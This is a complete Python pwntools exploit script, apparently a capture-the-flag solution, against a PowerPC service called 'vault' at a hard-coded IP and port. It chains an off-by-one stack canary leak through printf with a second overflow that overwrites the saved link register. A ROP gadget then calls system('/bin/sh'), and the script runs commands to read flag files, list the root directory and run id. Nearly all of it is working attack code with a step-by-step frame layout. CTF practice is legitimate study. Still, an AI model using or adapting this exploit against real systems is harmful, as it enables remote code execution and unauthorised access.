#!/usr/bin/env python3
"""PWN#Delta -- remote exploit for 169.58.126.107:5011.

Target: ``vault`` -- 32-bit big-endian PowerPC, statically linked, non-PIE,
not stripped.  No seccomp; ``system`` and ``/bin/sh`` are both present.

Bug
---
``vuln`` has a 64-byte buffer at ``r31+28`` followed by a stack canary at
``r31+92``.  The first ``read(0, buf, 65)`` writes one byte past the buffer,
clobbering the canary's most-significant byte.  On big-endian glibc the canary
terminator is ``0x00``, so overwriting it with a non-zero byte lets the
subsequent ``printf("Hello, %s\\n", buf)`` leak the remaining three canary
bytes.  The second ``read(0, buf, 108)`` overflows up to and including the
saved LR at ``r31+116`` (buffer offset 88).

Return chain
------------
After the epilogue ``r1 = r31_orig + 112`` and ``r30`` / ``r31`` / ``LR`` are
restored from the buffer.  We jump to the gadget at ``0x10022ad0``:

    lwz   r3, -0x7fa4(r30)   ; r3 = *(r30 - 0x7fa4)
    lwz   r0,  0x14(r1)      ; LR = *(r1 + 0x14)  (buffer offset 104)
    lwz   r30, 8(r1)
    addi  r1,  r1, 0x10
    mtlr  r0
    blr                      ; -> system("/bin/sh")

Setting ``r30 = 0x100aea8c + 0x7fa4 = 0x100b6a30`` makes
``r3 = *(0x100aea8c) = 0x10074850`` which is the ``/bin/sh`` string (a
``.got2`` slot happens to hold that pointer), and the saved LR slot holds
``system`` (``0x100020d0``).

Frame map (buffer offset):
    0..63   filler
    64..67  stack canary (big-endian, MSB 0x00)
    68..75  filler
    76..79  saved r30          = 0x100b6a30
    80..83  saved r31          = junk
    84..87  r1+0               = junk
    88..91  saved LR           = 0x10022ad0 (gadget)
    92..95  r1+8               = junk
    96..99  r1+0xc             = junk
    100..103 r1+0x10           = junk
    104..107 r1+0x14           = 0x100020d0 (system)
"""
import argparse
import re
import socket
import sys
import time

from pwn import context, log, p32, remote

context.log_level = "error"

HOST = "169.58.126.107"
PORT = 5011

CANARY_OFF   = 64
SYSTEM       = 0x100020D0
GADGET       = 0x10022AD0
R30_VAL      = 0x100B6A30          # 0x100aea8c + 0x7fa4
NAME_PROMPT  = b"Enter your name: "
MSG_PROMPT   = b"Leave a message for the vault keeper: "


def p32b(x):
    return p32(x, endian="big")


def build_payload(canary):
    payload  = b"A" * 64
    payload += p32b(canary)        # 64..67
    payload += b"B" * 8            # 68..75
    payload += p32b(R30_VAL)       # 76..79 saved r30
    payload += p32b(0)             # 80..83 saved r31
    payload += p32b(0)             # 84..87 r1+0
    payload += p32b(GADGET)        # 88..91 saved LR
    payload += p32b(0)             # 92..95 r1+8
    payload += p32b(0)             # 96..99 r1+0xc
    payload += p32b(0)             # 100..103 r1+0x10
    payload += p32b(SYSTEM)        # 104..107 r1+0x14 -> system
    assert len(payload) == 108, len(payload)
    return payload


def exploit_once(args, dbg=False):
    io = remote(args.host, args.port, timeout=10)
    try:
        try:
            io.sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        except Exception:
            pass

        io.recvuntil(NAME_PROMPT, timeout=8)

        # Stage 1: overwrite canary MSB and leak the other three bytes.
        io.send(b"A" * 64 + b"\x41")
        data = io.recvuntil(MSG_PROMPT, timeout=8)
        if dbg:
            print("stage1:", repr(data))

        if not data.endswith(MSG_PROMPT):
            raise ValueError("no message prompt")
        body = data[: -len(MSG_PROMPT)]
        if not body.startswith(b"Hello, "):
            raise ValueError("no Hello prefix")
        body = body[len(b"Hello, "):]
        if body.endswith(b"\n"):
            body = body[:-1]
        # body = 65 'A' + 3 canary bytes + padding, NUL-terminated
        if len(body) < 68 or body[64] != 0x41:
            raise ValueError(f"bad leak len={len(body)} body={body!r}")
        canary = (body[65] << 16) | (body[66] << 8) | body[67]
        if dbg:
            print(f"leak body={body!r} canary={canary:#010x}")

        # Stage 2: full overflow -> gadget -> system("/bin/sh").
        io.send(build_payload(canary))
        time.sleep(0.3)
        io.sendline(
            b"cat /flag/flag.txt 2>/dev/null; cat /flag 2>/dev/null; "
            b"cat flag.txt 2>/dev/null; cat flag 2>/dev/null; "
            b"ls -la / 2>/dev/null; id 2>/dev/null; echo __DONE__"
        )
        return io.recvrepeat(5)
    finally:
        io.close()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default=HOST)
    ap.add_argument("--port", type=int, default=PORT)
    ap.add_argument("--debug", action="store_true")
    ap.add_argument("--attempts", type=int, default=10)
    args = ap.parse_args()

    for attempt in range(1, args.attempts + 1):
        try:
            out = exploit_once(args, dbg=args.debug)
        except Exception as e:
            log.warning(f"attempt {attempt}: {e!r}")
            time.sleep(0.2)
            continue
        if args.debug:
            print("stage2:", repr(out))
        m = re.search(rb"[A-Za-z0-9_]{2,20}\{[^}\n]{1,200}\}", out)
        if m:
            print(f"[+] FLAG: {m.group(0).decode()}")
            return 0
        log.warning(f"attempt {attempt}: no flag; tail={out[-200:]!r}")
    print("[-] exploit failed")
    return 1


if __name__ == "__main__":
    sys.exit(main())
